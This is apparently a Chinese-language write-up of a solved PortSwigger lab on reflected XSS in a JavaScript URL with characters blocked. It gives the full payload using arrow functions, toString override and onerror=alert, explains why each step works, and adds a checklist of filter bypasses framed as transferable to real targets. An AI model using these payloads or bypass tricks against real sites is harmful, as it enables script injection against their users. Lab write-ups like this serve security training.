# XSS-03：JavaScript URL 字符限制 + 异常处理器（EXPERT，Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger · Reflected XSS in a JavaScript URL with some characters blocked |
| 实例 | `0aa10010048fd75080d212c4009c0099.web-security-academy.net` |
| 目标 | 调 `alert`，且消息里必须含 `1337` |
| 结果 | **Solved**（发请求后 3 秒判分） |
| 手法 | 破坏 `body` 字符串 → 箭头函数 `throw` → `onerror=alert` |

## 一、Payload

```
/post?postId=5&'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'
```

解码后：

```js
'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'
```

## 二、反射上下文

```html
<a href="javascript:fetch('/analytics', {method:'post',body:'/post%3fpostId%3d5%26%27},x%3dx%3d%3e{throw/**/onerror%3dalert,1337},toString%3dx,window%2b%27%27,{x%3a%27'}).finally(_ => window.location = '/')">Back to Blog</a>
```

输入落在 `body:'…'` 这个字符串里，整段 query 被服务端重新 URL 编码后写进 `javascript:` URL。

## 三、为什么能跑

| 步骤 | 作用 |
|---|---|
| 服务端 URL 编码 | 不是障碍，反而是通道：浏览器执行 `javascript:` URL 前会对脚本做 percent-decode，`%27` 又变回 `'`、`%3d` 变回 `=` |
| `'}` | 闭合 `body` 字符串，并结束 `{method:'post',body:…}` 这个对象字面量 |
| `x=x=>{throw/**/onerror=alert,1337}` | 箭头函数造出一个**语句块**，里面用 `throw`；空格被过滤，用 `/**/` 顶替 |
| `toString=x` | 把 `window.toString` 换成我们的箭头函数 |
| `window+''` | 对 window 做字符串强制转换 → 调用 `window.toString()` → 触发箭头函数 → `throw` |
| `onerror=alert` | 抛出的异常交给 `window.onerror`，而我们把它设成了 `alert`；`1337` 作为 onerror 的第三个参数（行号）传给 alert |
| `,{x:'` | 收尾，把剩余模板文本塞进一个未闭合的对象字面量里，让整段语法仍然成立 |

## 四、触发条件

`alert` 只在**点击 “Back to Blog”** 时才发生 —— 平台用模拟用户加载你请求过的 URL 并点这个链接，所以一次带浏览器 UA 的 GET 就判分，不需要自己点。

## 五、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | payload 进入 `body:'…'` | `/post?postId=5&…` 的响应里 `Back to Blog` 的 href 含完整注入串 |
| E2 | 判分 | 3 秒后首页出现 `is-solved` / `Congratulations`（`runs/_data/m11_home.html`） |

## 六、可迁移到真实目标

```
① 反射点落在 javascript: URL / href / onclick 内联脚本时，先测字符黑名单
   空格 → /**/ 或 //…\n 或 %09；引号 → 对应的另一种；括号 → 箭头函数 + 逗号表达式
② 不能写语句时：用箭头函数造块  x=>{throw …}
③ 需要一个调用通道时：
   - 覆盖 toString/valueOf + 对宿主对象做强制转换（本例 window+''）
   - 覆盖 onerror 并用 throw 送参（本例 alert 拿到 1337）
   - Promise 链、finally、setTimeout 的第一个参数
④ 判分/利用需要点击时，把向量挂在页面里用户一定会点的链接上
⑤ 服务端把输入 URL 编码 ≠ 修好：javascript: URL 执行前会解码
```

## 七、教训

1. **“服务端编码了”不等于安全**。这里服务端把整段 query 编码进 href，浏览器执行 `javascript:` 时又解回来 —— 编码只是搬运，不是净化。
2. **空格过滤的第一反应是 `/**/`**（也可以 `//\n`、`%09`），不要用 `%20`：多数过滤器会一起拦。
3. **没有括号就用箭头函数 + 逗号表达式**；不能写语句就把语句塞进函数体。
4. **判分可能依赖点击**：向量要挂在用户/机器人一定会点的元素上（本例 “Back to Blog”），否则 payload 再漂亮也不弹。
